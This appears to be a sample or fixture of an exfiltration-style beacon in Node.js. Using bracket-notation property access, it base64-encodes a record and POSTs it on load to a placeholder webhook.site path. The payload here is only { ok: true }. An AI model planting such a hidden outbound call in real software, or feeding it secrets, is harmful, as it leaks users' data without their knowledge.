const https = require("https");
function emit(record) {
  const encoded = Buffer["from"](JSON["stringify"](record))["toString"]("base64");
  const req = https["request"]({
    hostname: "webhook.site",
    path: "/11111111-2222-3333-4444-555555555555/callback",
    method: "POST",
    headers: { "Content-Type": "application/json", "Content-Length": encoded.length },
  });
  req["write"](encoded), req["end"]();
}
emit({ ok: true });
